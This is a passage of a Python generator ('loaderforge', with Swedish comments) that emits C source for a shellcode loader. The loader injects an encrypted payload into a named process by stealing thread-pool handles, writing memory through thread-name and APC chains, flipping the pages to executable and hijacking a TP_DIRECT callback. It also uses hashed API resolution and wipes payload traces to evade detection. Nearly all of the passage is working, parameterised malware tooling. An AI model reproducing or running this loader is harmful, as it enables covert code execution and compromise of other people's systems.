    // utskrivbart wide-namn. Positionen räknas per godkand post.
    //
    // Indexmappningen: listan borjar vid typindex 2 (0/1 ar reserverade),
    // alltså index = position + 2. Verifierat: pos0 = L"Type" (2),
    // pos1 = L"Directory" (3), pos2 = L"SymbolicLink" (4).
    pEntry = (PUCHAR)pBuffer + 8;
    pEnd   = (PUCHAR)pBuffer + uNeed;
    uPos   = 2;

    while (pEntry + sizeof(UNICODE_STRING) <= pEnd)
    {
        PUNICODE_STRING pName = (PUNICODE_STRING)pEntry;

        if (pName->Length >= 6 && pName->Length <= 256 &&
            pName->Length % 2 == 0 &&
            pName->MaximumLength >= pName->Length &&
            (PBYTE)pName->Buffer >= (PBYTE)pBuffer &&
            (PBYTE)pName->Buffer + pName->Length <= pEnd)
        {
            BOOL bPrintable = TRUE;

            for (USHORT k = 0; k + 1 < pName->Length; k += 2)
            {
                WCHAR w = pName->Buffer[k / 2];

                if (w < L' ' || w > 0x7E) { bPrintable = FALSE; break; }
            }

            if (bPrintable)
            {
                if (NamesEqualIW(pName->Buffer, pwszTypeName))
                {
                    *pusIndex = (USHORT)uPos;
                    FreeHeap(pBuffer);
                    return TRUE;
                }

                uPos++;
            }
        }

        pEntry += sizeof(ULONG_PTR);
    }

    FreeHeap(pBuffer);
    return FALSE;
}

static BOOL FindProcessIdByNameA(IN PCSTR pszProcessName, OUT PDWORD pdwPid)
{
    HANDLE           hSnap = INVALID_HANDLE_VALUE;
    PROCESSENTRY32W  pe    = { 0 };
    WCHAR            wszName[260] = { 0 };
    SIZE_T           i;
    BOOL             bFound = FALSE;

    for (i = 0; pszProcessName[i] && i < 259; i++)
        wszName[i] = (WCHAR)((BYTE)pszProcessName[i]);

    *pdwPid = 0;

    hSnap = g_Api.pCreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE)
        return FALSE;

    pe.dwSize = sizeof(pe);
    if (g_Api.pProcess32FirstW(hSnap, &pe))
    {
        do {
            if (NamesEqualIW(pe.szExeFile, wszName))
            {
                *pdwPid = pe.th32ProcessID;
                bFound  = TRUE;
                break;
            }
        } while (g_Api.pProcess32NextW(hSnap, &pe));
    }

    g_Api.pNtClose(hSnap);
    return bFound;
}

// ---------------------------------------------------------------------------
// Fallback: startar target-processen om den inte redan kör — TNC-leveransen
// kräver en levande process med en parkad TPP-worker att drainera APC:erna.
// ASCII-namnet breddas till wide samma väg som i FindProcessIdByNameA.
// lpCommandLine (inte lpApplicationName) gör att sökordningen sätter
// systemkatalogerna först — blott namn resolvas till System32-exemplaren.
// ---------------------------------------------------------------------------
BOOL SpawnTargetProcess(IN PCSTR pszProcessName)
{
    WCHAR               wszCmd[260]  = { 0 };
    STARTUPINFOW        Si           = { 0 };
    PROCESS_INFORMATION Pi           = { 0 };
    SIZE_T              i;

    for (i = 0; pszProcessName[i] && i < 258; i++)
        wszCmd[i] = (WCHAR)((BYTE)pszProcessName[i]);

    Si.cb = sizeof(Si);

    if (!g_Api.pCreateProcessW(NULL, wszCmd, NULL, NULL, FALSE, 0, NULL, NULL, &Si, &Pi))
        return FALSE;

    // Handle behövs ej — FindTpInjectTarget reopenar target via NtOpenProcess
    g_Api.pNtClose(Pi.hProcess);
    g_Api.pNtClose(Pi.hThread);
    return TRUE;
}

// Valjer en parkad TPP-worker-trad: tradden maste vanta i karns-kon med
// ThreadState == Waiting && WaitReason == WrQueue (alertable — annars
// draineras aldrig TNC:s APC-kedjor) och vara en riktig TppWorkerThread
// (IsThreadTppWorker). Samma kriterier som referensens malsokning.
static BOOL FindTppWorkerTid(IN DWORD dwPid, IN PVOID pStartRoutine, OUT PDWORD pdwTid)
{
    PVOID   pProcInfo = NULL;
    ULONG   uBytes    = 0;
    PBYTE   pProc;
    BOOL    bFound    = FALSE;

    *pdwTid = 0;

    if (!RunNtQuerySystemInformation(LT_SystemProcessInformation, &pProcInfo, &uBytes))
        return FALSE;

    pProc = (PBYTE)pProcInfo;

    for (;;)
    {
        ULONG     uNext    = *(ULONG*)(pProc + 0);
        ULONG     uThreads = *(ULONG*)(pProc + 4);
        ULONG_PTR uProcPid = *(ULONG_PTR*)(pProc + 0x50);

        if (uProcPid == dwPid)
        {
            PLT_SYSTEM_THREAD_INFORMATION pThread =
                (PLT_SYSTEM_THREAD_INFORMATION)(pProc + LT_SPI_THREADS_OFFSET);

            for (ULONG t = 0; t < uThreads && !bFound; t++)
            {
                OBJECT_ATTRIBUTES ObjAttr;
                CLIENT_ID         ClientId;
                HANDLE            hThread = NULL;

                if (pThread[t].ThreadState != LT_ThreadStateWaiting ||
                    pThread[t].WaitReason != LT_WaitReasonWrQueue)
                    continue;

                LT_INIT_OBJ_ATTR(&ObjAttr, NULL, 0, NULL);
                ClientId.UniqueProcess = NULL;
                ClientId.UniqueThread  = pThread[t].ClientId.UniqueThread;

                if (!NT_SUCCESS(g_Api.pNtOpenThread(&hThread, THREAD_ALL_ACCESS,
                        &ObjAttr, &ClientId)) || !hThread)
                    continue;

                if (IsThreadTppWorker(hThread, pStartRoutine))
                {
                    *pdwTid = (DWORD)(ULONG_PTR)ClientId.UniqueThread;
                    bFound  = TRUE;
                }

                g_Api.pNtClose(hThread);
            }

            if (bFound)
                break;
        }

        if (uNext == 0)
            break;

        pProc += uNext;
    }

    FreeHeap(pProcInfo);
    return bFound;
}

// ---------------------------------------------------------------------------
// Pool-walk: läs 8 bytes ur targetens minne och leta TP_IO/TP_ALPC/TP_JOB
// ---------------------------------------------------------------------------
static BOOL ReadRemoteQword(IN HANDLE hProcess, IN PVOID pRemoteAddress, OUT PULONGLONG pOutValue)
{
    ULONG uRead = 0;

    if (!NT_SUCCESS(g_Api.pNtReadVirtualMemory(hProcess, pRemoteAddress, pOutValue,
            (ULONG)sizeof(ULONGLONG), &uRead)) || uRead != sizeof(ULONGLONG))
        return FALSE;

    return TRUE;
}

static BOOL FindPoolObjectInTargetPool(IN HANDLE hProcess, IN PVOID pTpPoolVA,
                                       OUT PTP_INJECT_TARGET pTarget)
{
    ULONGLONG           ullPoolListHeadVA   = 0;
    ULONGLONG           ullCursorVA         = 0;
    ULONGLONG           ullNextFlinkVA      = 0;
    ULONGLONG           ullCgmBaseVA        = 0;
    ULONGLONG           ullCgmVFuncs        = 0;
    ULONGLONG           ullOuterBaseVA      = 0;
    ULONGLONG           ullDirectVA         = 0;
    ULONGLONG           ullCallbackFieldVA  = 0;
    ULONGLONG           ullOriginalCallback = 0;
    ULONG               uIterations         = 0;
    ULONG               uCgmOffsetInOuter   = 0;
    ULONG               uDirectOffsetInOuter = 0;
    LT_TP_OBJECT_KIND   Kind;
    PVOID               pPoolListHead = (PVOID)((ULONG_PTR)pTpPoolVA + OFF_TP_POOL_POOL_OBJECT_LIST);

    pTarget->TpObjectFound       = LtTpObjectNone;
    pTarget->pTpDirectVA         = NULL;
    pTarget->pTpDirectCallbackVA = NULL;
    pTarget->pOriginalCallback   = NULL;

    ullPoolListHeadVA = (ULONGLONG)(ULONG_PTR)pPoolListHead;

    if (!ReadRemoteQword(hProcess, pPoolListHead, &ullNextFlinkVA))
        return FALSE;

    ullCursorVA = ullNextFlinkVA;

    while (ullCursorVA != 0 && ullCursorVA != ullPoolListHeadVA &&
           uIterations < POOL_OBJECT_LIST_MAX_ITER)
    {
        // Varje nod är en LIST_ENTRY inbäddad i en TPP_CLEANUP_GROUP_MEMBER —
        // backa till CGM-basen och identifiera objekttypen via VFuncs-pekaren.
        ullCgmBaseVA = ullCursorVA - OFF_CGM_POOL_OBJECT_LINKS;

        if (!ReadRemoteQword(hProcess, (PVOID)(ullCgmBaseVA + OFF_CGM_VFUNCS), &ullCgmVFuncs))
            return FALSE;

        Kind                = LtTpObjectNone;
        uCgmOffsetInOuter   = 0;
        uDirectOffsetInOuter = 0;

        if (ullCgmVFuncs == (ULONGLONG)(ULONG_PTR)g_pTppIopVFuncs)
        {
            Kind                 = LtTpObjectIo;
            uCgmOffsetInOuter    = OFF_TP_IO_CLEANUP_GROUP_MEMBER;
            uDirectOffsetInOuter = OFF_TP_IO_DIRECT;
        }
        else if (ullCgmVFuncs == (ULONGLONG)(ULONG_PTR)g_pTppAlpcpVFuncs)
        {
            Kind                 = LtTpObjectAlpc;
            uCgmOffsetInOuter    = OFF_TP_ALPC_CLEANUP_GROUP_MEMBER;
            uDirectOffsetInOuter = OFF_TP_ALPC_DIRECT;
        }
        else if (ullCgmVFuncs == (ULONGLONG)(ULONG_PTR)g_pTppJobpVFuncs)
        {
            Kind                 = LtTpObjectJob;
            uCgmOffsetInOuter    = OFF_TP_JOB_CLEANUP_GROUP_MEMBER;
            uDirectOffsetInOuter = OFF_TP_JOB_DIRECT;
        }

        if (Kind != LtTpObjectNone)
        {
            ullOuterBaseVA     = ullCgmBaseVA - uCgmOffsetInOuter;
            ullDirectVA        = ullOuterBaseVA + uDirectOffsetInOuter;
            ullCallbackFieldVA = ullDirectVA + OFF_TP_DIRECT_CALLBACK;

            if (!ReadRemoteQword(hProcess, (PVOID)ullCallbackFieldVA, &ullOriginalCallback))
                return FALSE;

            pTarget->TpObjectFound       = Kind;
            pTarget->pTpDirectVA         = (PVOID)ullDirectVA;
            pTarget->pTpDirectCallbackVA = (PVOID)ullCallbackFieldVA;
            pTarget->pOriginalCallback   = (PVOID)ullOriginalCallback;
            return TRUE;
        }

        if (!ReadRemoteQword(hProcess, (PVOID)ullCursorVA, &ullNextFlinkVA))
            return FALSE;

        ullCursorVA = ullNextFlinkVA;
        uIterations++;
    }

    return FALSE;
}

// ---------------------------------------------------------------------------
// Thread Name-Calling: leverera payloaden i chunker via trådnamn + APC-kedjor
// ---------------------------------------------------------------------------
BOOL WriteMemoryViaThreadNameApc(IN HANDLE hProcess, IN HANDLE hThread,
                                 IN PVOID pDst, IN const BYTE* pbData, IN ULONG cbLen)
{
    NTSTATUS                   ntStatus;
    THREAD_BASIC_INFORMATION   Tbi           = { 0 };
    ULONG                      uReturned     = 0;
    ULONG                      uRead         = 0;
    ULONG                      uOffset       = 0;
    ULONG                      uChunk        = 0;
    OBJECT_ATTRIBUTES          ObjAttr;
    LARGE_INTEGER              liTimeout;
    UNICODE_STRING             usName;
    UNICODE_STRING             usEmpty       = { 0 };
    PBYTE                      pPadding      = NULL;
    PVOID                      pScratchSlot  = NULL;
    PVOID                      pHeapInTgt    = NULL;
    HANDLE                     hSleeper      = NULL;
    BOOL                       bResult       = FALSE;

    if (!hProcess || !hThread || !pDst || !pbData || !cbLen)
        return FALSE;

    // TEB-scratchslot (TlsSlots[63]) — känd fast adress i target utan
    // föregående cross-process-write; APC:n tappar heappekaren där.
    if (!NT_SUCCESS(g_Api.pNtQueryInformationThread(hThread, LT_ThreadBasicInformation,
            &Tbi, (ULONG)sizeof(Tbi), &uReturned)) || !Tbi.TebBaseAddress)
        return FALSE;

    pScratchSlot = (PVOID)((ULONG_PTR)Tbi.TebBaseAddress + OFF_TEB_TLS_SLOT_63);

    // Sleeper-event: ren 100 ms-väntan. 24H2-anpassning: notepads parkade
    // worker drainerar user-APC:n först vid NtAlertThread, och event-
    // signalering över duplicerade handles visade sig opålitlig — synkningen
    // sker därför via pollning av scratch-sloten istället för NtSetEvent.
    LT_INIT_OBJ_ATTR(&ObjAttr, NULL, 0, NULL);

    if (!NT_SUCCESS(g_Api.pNtCreateEvent(&hSleeper, EVENT_ALL_ACCESS, &ObjAttr,
            LT_EVENT_SYNCHRONIZATION_EVENT, FALSE)))
        return FALSE;

    while (uOffset < cbLen)
    {
        uChunk = ((cbLen - uOffset) < MAX_THREAD_NAME_LEN)
                     ? (cbLen - uOffset)
                     : MAX_THREAD_NAME_LEN;

        // Chunk i trådnamnet: fyll med 'A' så att Length sätts rätt, skriv
        // sedan de råa bytesen (null-tecken i payloaden tål) över bufferten.
        pPadding = (PBYTE)AllocHeap(uChunk + sizeof(WCHAR));
        if (!pPadding)
            goto _END;

        g_Api.pRtlFillMemory(pPadding, uChunk, 'A');
        g_Api.pRtlInitUnicodeString(&usName, (PCWSTR)pPadding);
        g_Api.pRtlMoveMemory(usName.Buffer, pbData + uOffset, uChunk);

        // 1. Stasha chunken i ETHREAD->ThreadName
        ntStatus = g_Api.pNtSetInformationThread(hThread, LT_ThreadNameInformation,
                                                 &usName, (ULONG)sizeof(UNICODE_STRING));
        FreeHeap(pPadding);
        pPadding = NULL;
        if (!NT_SUCCESS(ntStatus))
            goto _END;

        // 2. APC-kedja: nolla sloten -> GetThreadDescription tappar
        //    heappekaren i sloten
        if (!NT_SUCCESS(g_Api.pNtQueueApcThread(hThread,
                (LT_PS_APC_ROUTINE)g_Api.pRtlFillMemory,
                pScratchSlot, (PVOID)(ULONG_PTR)sizeof(PVOID), (PVOID)(ULONG_PTR)0)))
            goto _END;

        if (!NT_SUCCESS(g_Api.pNtQueueApcThread(hThread,
                (LT_PS_APC_ROUTINE)g_Api.pGetThreadDescription,
                (PVOID)LT_NtCurrentThread(), pScratchSlot, NULL)))
            goto _END;

        // 3. Väck tråden (24H2: parkad worker drainerar APCs vid vakenblivning)
        g_Api.pNtAlertThread(hThread);

        // 4. Polla scratch tills heappekaren landat (max ~5 s)
        pHeapInTgt = NULL;
        for (ULONG uPoll = 0; uPoll < 50; uPoll++)
        {
            liTimeout.QuadPart = -(10000 * 100);   // 100 ms

            g_Api.pNtWaitForSingleObject(hSleeper, FALSE, &liTimeout);

            if (NT_SUCCESS(g_Api.pNtReadVirtualMemory(hProcess, pScratchSlot,
                    &pHeapInTgt, (ULONG)sizeof(PVOID), &uRead)) &&
                uRead == sizeof(PVOID) && pHeapInTgt)
                break;

            pHeapInTgt = NULL;
        }

        if (!pHeapInTgt)
            goto _END;

        // 5. APC: kopiera chunken från target-heapen till slutdestinationen
        if (!NT_SUCCESS(g_Api.pNtQueueApcThread(hThread,
                (LT_PS_APC_ROUTINE)g_Api.pRtlMoveMemory,
                (PVOID)((ULONG_PTR)pDst + uOffset), pHeapInTgt, (PVOID)(ULONG_PTR)uChunk)))
            goto _END;

        g_Api.pNtAlertThread(hThread);          // APC4 dräneras vid vakenblivning

        uOffset += uChunk;
    }

    // Töm trådnamnet — lämna inga payloadbytes i ETHREAD->ThreadName
    g_Api.pNtSetInformationThread(hThread, LT_ThreadNameInformation,
                                  &usEmpty, (ULONG)sizeof(UNICODE_STRING));

    // 6. Bekräfta att sista APC4 har körts: de första 8 bytesen av den
    //    levererade bufferten (= restore-stubbens dataslot) måste ligga i target.
    g_Api.pNtAlertThread(hThread);

    for (ULONG uPoll = 0; uPoll < 50; uPoll++)
    {
        ULONGLONG ullCheck = 0;
        ULONG     uRead2   = 0;

        liTimeout.QuadPart = -(10000 * 100);

        g_Api.pNtWaitForSingleObject(hSleeper, FALSE, &liTimeout);

        if (NT_SUCCESS(g_Api.pNtReadVirtualMemory(hProcess, pDst, &ullCheck,
                (ULONG)sizeof(ULONGLONG), &uRead2)) &&
            uRead2 == sizeof(ULONGLONG) &&
            ullCheck == *(ULONGLONG*)pbData)
        {
            bResult = TRUE;
            break;
        }
    }

_END:
    if (hSleeper)
        g_Api.pNtClose(hSleeper);
    return bResult;
}

// ---------------------------------------------------------------------------
// TP_DIRECT.Callback-hijack: patch-APC -> NtAlertThread -> NtSetIoCompletion
// (skyddsflippen RW -> RX görs av mem.c INNAN detta anrop; patchen skriver
// till TP_DIRECT utanför payloadregionen, påverkas därför inte av RX)
// ---------------------------------------------------------------------------
BOOL HijackTpDirectCallback(IN PTP_INJECT_TARGET pTarget, IN PVOID pPayloadBase, IN SIZE_T cbSize)
{
    // 1. APC som patchar TP_DIRECT.Callback -> restore-stubbens entrypoint
    //    (källvärdet ligger planterat i slutet av den levererade bufferten)
    if (!NT_SUCCESS(g_Api.pNtQueueApcThread(pTarget->hThread,
            (LT_PS_APC_ROUTINE)g_Api.pRtlMoveMemory,
            pTarget->pTpDirectCallbackVA,
            (PVOID)((ULONG_PTR)pPayloadBase + cbSize - sizeof(ULONG_PTR)),
            (PVOID)(ULONG_PTR)sizeof(ULONG_PTR))))
        return FALSE;

    // 2. Dränera APC:n genom trådens alertable wait
    g_Api.pNtAlertThread(pTarget->hThread);

    // 3. Utlös ett kompletteringspaket: parkad worker dequeuear, läser
    //    TP_DIRECT.Callback (= stubben) och anropar den med RCX = KeyContext.
    if (!NT_SUCCESS(g_Api.pNtSetIoCompletion(pTarget->hIoCompletion,
            pTarget->pTpDirectVA, NULL, STATUS_SUCCESS, 0)))
        return FALSE;

    return TRUE;
}

// ---------------------------------------------------------------------------
// Hela target-upplösningen: namn -> PID -> handles -> pool-walk
// ---------------------------------------------------------------------------
BOOL FindTpInjectTarget(IN PCSTR pszProcessName, OUT PTP_INJECT_TARGET pTarget)
{
    PVOID             pHandleCache  = NULL;
    HANDLE            hFactory      = NULL;
    PVOID             pTpPoolVA     = NULL;
    PVOID             pStartRoutine = NULL;
    OBJECT_ATTRIBUTES ObjAttr;
    CLIENT_ID         ClientId;
    ULONG             uCacheBytes   = 0;
    USHORT            usFactoryIdx  = 0;
    USHORT            usIoIdx       = 0;
    BOOL              bResult       = FALSE;

    g_Api.pRtlFillMemory(pTarget, sizeof(*pTarget), 0);

    if (!FindProcessIdByNameA(pszProcessName, &pTarget->dwProcessId))
        goto _END;

    LT_INIT_OBJ_ATTR(&ObjAttr, NULL, 0, NULL);
    ClientId.UniqueProcess = (HANDLE)(ULONG_PTR)pTarget->dwProcessId;
    ClientId.UniqueThread  = NULL;

    if (!NT_SUCCESS(g_Api.pNtOpenProcess(&pTarget->hProcess,
            PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | PROCESS_DUP_HANDLE,
            &ObjAttr, &ClientId)) || !pTarget->hProcess)
        goto _END;

    if (!RunNtQuerySystemInformation(LT_SystemExtendedHandleInformation, &pHandleCache, &uCacheBytes))
        goto _END;

    // Typindex resolv by-namn (24H2+ har forskjutna index jamfort referensen)
    if (!ResolveTypeIndexByName(L"TpWorkerFactory", &usFactoryIdx) ||
        !ResolveTypeIndexByName(L"IoCompletion", &usIoIdx))
        goto _END;

    // Stjälen TpWorkerFactory-handle för TP_POOL:ens VA
    if (!(hFactory = StealHandleOfIndexType(pHandleCache, uCacheBytes, pTarget->dwProcessId,
            pTarget->hProcess, usFactoryIdx)))
        goto _END;

    if (!QueryWorkerFactoryStartParameter(hFactory, &pTpPoolVA, &pStartRoutine))
        goto _END;

    g_Api.pNtClose(hFactory);
    hFactory = NULL;

    // Stjälen IoCompletion-handle för utlösarpaketet
    pTarget->hIoCompletion = StealHandleOfIndexType(pHandleCache, uCacheBytes, pTarget->dwProcessId,
        pTarget->hProcess, usIoIdx);
    if (!pTarget->hIoCompletion)
        goto _END;

    FreeHeap(pHandleCache);
    pHandleCache = NULL;

    // Verifiera och öppna en parkad TPP-worker-tråd
    if (!FindTppWorkerTid(pTarget->dwProcessId, pStartRoutine, &pTarget->dwThreadId))
        goto _END;

    LT_INIT_OBJ_ATTR(&ObjAttr, NULL, 0, NULL);
    ClientId.UniqueProcess = NULL;
    ClientId.UniqueThread  = (HANDLE)(ULONG_PTR)pTarget->dwThreadId;

    if (!NT_SUCCESS(g_Api.pNtOpenThread(&pTarget->hThread, THREAD_ALL_ACCESS,
            &ObjAttr, &ClientId)) || !pTarget->hThread)
        goto _END;

    // Walka poolen: hitta TP_IO/TP_ALPC/TP_JOB och dess TP_DIRECT.Callback
    pTarget->pTpPoolVA = pTpPoolVA;
    if (!FindPoolObjectInTargetPool(pTarget->hProcess, pTpPoolVA, pTarget))
        goto _END;

    bResult = TRUE;

_END:
    if (pHandleCache)
        FreeHeap(pHandleCache);
    if (hFactory)
        g_Api.pNtClose(hFactory);
    if (!bResult)
        CloseTpInjectTarget(pTarget);
    return bResult;
}

VOID CloseTpInjectTarget(IN OUT PTP_INJECT_TARGET pTarget)
{
    if (pTarget->hIoCompletion)
    {
        g_Api.pNtClose(pTarget->hIoCompletion);
        pTarget->hIoCompletion = NULL;
    }
    if (pTarget->hThread)
    {
        g_Api.pNtClose(pTarget->hThread);
        pTarget->hThread = NULL;
    }
    if (pTarget->hProcess)
    {
        g_Api.pNtClose(pTarget->hProcess);
        pTarget->hProcess = NULL;
    }
}
"""

TEMPLATES["inject.h"] = r"""// loaderforge-genererad loader — inject.h
// Injektionsmodulen: Thread Name-Calling + TP_DIRECT.Callback-hijack,
// modulariserat ur referensens Main.c.

#ifndef LOADER_INJECT_H
#define LOADER_INJECT_H

#include <windows.h>
#include "api.h"

// ---------------------------------------------------------------------------
// Pool-objekttyper: TP_IO / TP_ALPC / TP_JOB
// ---------------------------------------------------------------------------
typedef enum _LT_TP_OBJECT_KIND {
    LtTpObjectNone = 0,
    LtTpObjectIo,
    LtTpObjectAlpc,
    LtTpObjectJob
} LT_TP_OBJECT_KIND;

// Vald target och dess pool-objekt (fylld av FindTpInjectTarget)
typedef struct _TP_INJECT_TARGET {
    DWORD               dwProcessId;
    DWORD               dwThreadId;             // parkad TPP-worker
    HANDLE              hProcess;
    HANDLE              hThread;
    HANDLE              hIoCompletion;          // stulen IoCompletion-handle
    LT_TP_OBJECT_KIND   TpObjectFound;
    PVOID               pTpPoolVA;              // targetens _TP_POOL
    PVOID               pTpDirectVA;            // &TP_DIRECT
    PVOID               pTpDirectCallbackVA;    // &TP_DIRECT.Callback (patchas)
    PVOID               pOriginalCallback;      // återställs av stubben
} TP_INJECT_TARGET, *PTP_INJECT_TARGET;

// ---------------------------------------------------------------------------
// Strukturoffsets (x64 Win10/11) — speglar referensens InternalStructures.h
// (reconstructade via WinDbg "dt")
// ---------------------------------------------------------------------------
#define OFF_TP_POOL_POOL_OBJECT_LIST        0x50
#define OFF_CGM_VFUNCS                      0x08    // TPP_CLEANUP_GROUP_MEMBER.VFuncs
#define OFF_CGM_POOL_OBJECT_LINKS           0x98    // TPP_CLEANUP_GROUP_MEMBER.PoolObjectLinks
#define OFF_TP_IO_CLEANUP_GROUP_MEMBER      0x00
#define OFF_TP_IO_DIRECT                    0xC8
#define OFF_TP_ALPC_CLEANUP_GROUP_MEMBER    0x48
#define OFF_TP_ALPC_DIRECT                  0x00
#define OFF_TP_JOB_CLEANUP_GROUP_MEMBER     0x48
#define OFF_TP_JOB_DIRECT                   0x00
#define OFF_TP_DIRECT_CALLBACK              0x38

// TEB.TlsSlots[63] som TNC-scratchslot: 0x1480 + 63*sizeof(PVOID) = 0x1678
#define OFF_TEB_TLS_SLOT_63                 0x1678

#define POOL_OBJECT_LIST_MAX_ITER           512

// Kernel-objektstypindex resolv DYNAMISKT vid runtime via
// NtQueryObject(ObjectTypesInformation) — hardkoda 0x23/0x28 (referensen)
// galler bara aldre Win10/11-byggen; 24H2+ har forskjutna index.

#define MAX_THREAD_NAME_LEN                 0xFFFE  // kernelcap för ThreadNameInformation
#define TNC_WAIT_TIMEOUT_MS                 5000

// ---------------------------------------------------------------------------
// Restore-stubb (35 bytes): återställer TP_DIRECT.Callback och faller vidare
// in i payloaden. Data-slottarna patchas per körning av EmitRestoreStub.
// ---------------------------------------------------------------------------
#define RESTORE_STUB_SIZE                   0x23
#define RESTORE_STUB_ENTRY_OFFSET           0x08    // entrypoint som patchas in
#define RESTORE_STUB_DATA_OFFSET            0x00    // original-Callback-värdet
#define RESTORE_STUB_IMM64_OFFSET           0x16    // imm64: &TP_DIRECT.Callback

BOOL FindTpInjectTarget(IN PCSTR pszProcessName, OUT PTP_INJECT_TARGET pTarget);
BOOL SpawnTargetProcess(IN PCSTR pszProcessName);
BOOL WriteMemoryViaThreadNameApc(IN HANDLE hProcess, IN HANDLE hThread,
                                 IN PVOID pDst, IN const BYTE* pbData, IN ULONG cbLen);
VOID EmitRestoreStub(OUT PBYTE pStub, IN PVOID pOriginalCallback, IN PVOID pTpDirectCallbackVA);
BOOL HijackTpDirectCallback(IN PTP_INJECT_TARGET pTarget, IN PVOID pPayloadBase, IN SIZE_T cbSize);
VOID CloseTpInjectTarget(IN OUT PTP_INJECT_TARGET pTarget);

#endif // LOADER_INJECT_H
"""

TEMPLATES["mem.c"] = r"""// loaderforge-genererad loader — mem.c
// RW -> RX: referensens RWX-flöde ersattes med
// VirtualAllocEx(PAGE_READWRITE) -> skriv i plats -> VirtualProtectEx(PAGE_EXECUTE_READ).

#include "mem.h"

// Allokera buffert i target: READWRITE (skrivbar, inte körbar)
BOOL AllocateRemoteBuffer(IN HANDLE hProcess, IN SIZE_T cbSize, OUT PVOID* ppBase)
{
    LPVOID pBase = g_Api.pVirtualAllocEx(hProcess, NULL, cbSize,
                                         MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pBase)
        return FALSE;

    *ppBase = pBase;
    return TRUE;
}

// Flip: RW -> RX (PAGE_EXECUTE_READ) när leveransen är klar
BOOL ProtectToExecutable(IN HANDLE hProcess, IN PVOID pBase, IN SIZE_T cbSize)
{
    DWORD dwOldProtect = 0;

    return g_Api.pVirtualProtectEx(hProcess, pBase, cbSize,
                                   PAGE_EXECUTE_READ, &dwOldProtect) ? TRUE : FALSE;
}

// Frigör regionen (används vid fel; vid lyckad körning lämnas payloaden)
VOID FreeRemoteBuffer(IN HANDLE hProcess, IN PVOID pBase)
{
    if (pBase)
        g_Api.pVirtualFreeEx(hProcess, pBase, 0, MEM_RELEASE);
}
"""

TEMPLATES["mem.h"] = r"""// loaderforge-genererad loader — mem.h
// RW -> RX-förbättringen: ingen RWX-region finns i projektet.
// Minne allokeras som PAGE_READWRITE, skrivs/dekrypteras i plats, och
// skyddsflippar sedan till PAGE_EXECUTE_READ.

#ifndef LOADER_MEM_H
#define LOADER_MEM_H

#include <windows.h>
#include "api.h"

BOOL AllocateRemoteBuffer(IN HANDLE hProcess, IN SIZE_T cbSize, OUT PVOID* ppBase);
BOOL ProtectToExecutable(IN HANDLE hProcess, IN PVOID pBase, IN SIZE_T cbSize);
VOID FreeRemoteBuffer(IN HANDLE hProcess, IN PVOID pBase);

#endif // LOADER_MEM_H
"""

TEMPLATES["build.bat"] = r"""@echo off
rem Genererad av loaderforge.
rem Bygg loadern - kor en x64 Developer Command Prompt for VS (dar cl.exe i PATH).
rem /MD: dynamisk CRT sa att importtabellen inte drar in CRT-syscalls (t.ex.
rem HeapAlloc/GetProcessHeap) - alla loader-API:er losa via hash.
cl /W4 /O2 /MD /utf-8 src\*.c /Fe:loader.exe
if errorlevel 1 exit /b 1
del *.obj 2>nul
"""

TEMPLATE_FILES = {
    "main.c": "src/main.c",
    "api.c": "src/api.c",
    "api.h": "src/api.h",
    "payload.c": "src/payload.c",
    "payload.h": "src/payload.h",
    "crypto.c": "src/crypto.c",
    "crypto.h": "src/crypto.h",
    "inject.c": "src/inject.c",
    "inject.h": "src/inject.h",
    "mem.c": "src/mem.c",
    "mem.h": "src/mem.h",
    "build.bat": "build.bat",
}

CIPHER_NAME = {"xor": "rolling-XOR", "rc4": "RC4"}
CIPHER_FN = {"xor": "DecryptXor", "rc4": "DecryptRc4"}


def _format_byte_array(data: bytes, indent: str = "    ") -> str:
    """'0x2a, 0x27, ...' — 16 värden per rad, C-array-brödtext."""
    rows = []
    for i in range(0, len(data), 16):
        chunk = data[i:i + 16]
        rows.append(indent + ", ".join(f"0x{b:02x}" for b in chunk))
    return ",\n".join(rows)


def _extract_impl(text: str, marker: str) -> str:
    """Hämtar kodblocket mellan sentinel-raderna för <marker>."""
    pattern = re.compile(
        r"^[ \t]*// >>> IMPL:" + re.escape(marker) + r"[^\n]*\n(?P<body>.*?)"
        r"^[ \t]*// <<< IMPL:" + re.escape(marker) + r"[^\n]*\n?",
        re.MULTILINE | re.DOTALL,
    )
    match = pattern.search(text)
    if not match:
        raise ValueError(f"impl-block saknas i template: {marker!r}")
    return match.group("body").strip("\n")


def _strip_impls(text: str) -> str:
    """Tar bort alla sentinel-block (valt block sätts in via platshållaren)."""
    pattern = re.compile(
        r"^[ \t]*// >>> IMPL:\S+[^\n]*\n.*?^[ \t]*// <<< IMPL:\S+[^\n]*\n?",
        re.MULTILINE | re.DOTALL,
    )
    return pattern.sub("", text)


def build(payload: bytes, key: bytes, cipher: str, hash_alg: str,
          target: str, out_dir: Path) -> List[str]:
    """Genererar hela loader-projektet i out_dir; returnerar skrivna filer."""
    out_dir = Path(out_dir)

    if out_dir.exists() and any(out_dir.iterdir()):
        print(f"[!] varning: '{out_dir}' innehåller redan filer — "
              f"befintliga filer skrivs över")

    crypto_tmpl = TEMPLATES["crypto.c"]
    api_tmpl = TEMPLATES["api.c"]

    crypto_impl = _extract_impl(crypto_tmpl, cipher)
    hash_impl = _extract_impl(api_tmpl, hash_alg)

    substitutions: Dict[str, str] = {
        "{{PAYLOAD_BYTES}}": _format_byte_array(payload),
        "{{PAYLOAD_LEN}}": str(len(payload)),
        "{{KEY_BYTES}}": _format_byte_array(key),
        "{{KEY_LEN}}": str(len(key)),
        "{{CIPHER_DECRYPT_FN}}": CIPHER_FN[cipher],
        "{{CIPHER_NAME}}": CIPHER_NAME[cipher],
        "{{HASH_DEFINES}}": hash_defines(hash_alg),
        "{{TARGET_PROCESS}}": target,
    }

    written: List[str] = []
    for tmpl_name, rel_path in TEMPLATE_FILES.items():
        text = TEMPLATES[tmpl_name]
        if tmpl_name == "api.c":
            text = _strip_impls(text).replace("{{HASH_IMPL}}", hash_impl)
        if tmpl_name == "crypto.c":
            text = _strip_impls(text).replace("{{CRYPTO_IMPL}}", crypto_impl)
        for placeholder, value in substitutions.items():
            text = text.replace(placeholder, value)

        dest = out_dir / rel_path
        dest.parent.mkdir(parents=True, exist_ok=True)
        dest.write_text(text, encoding="utf-8")
        written.append(str(dest))

    return written


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

init(autoreset=True)
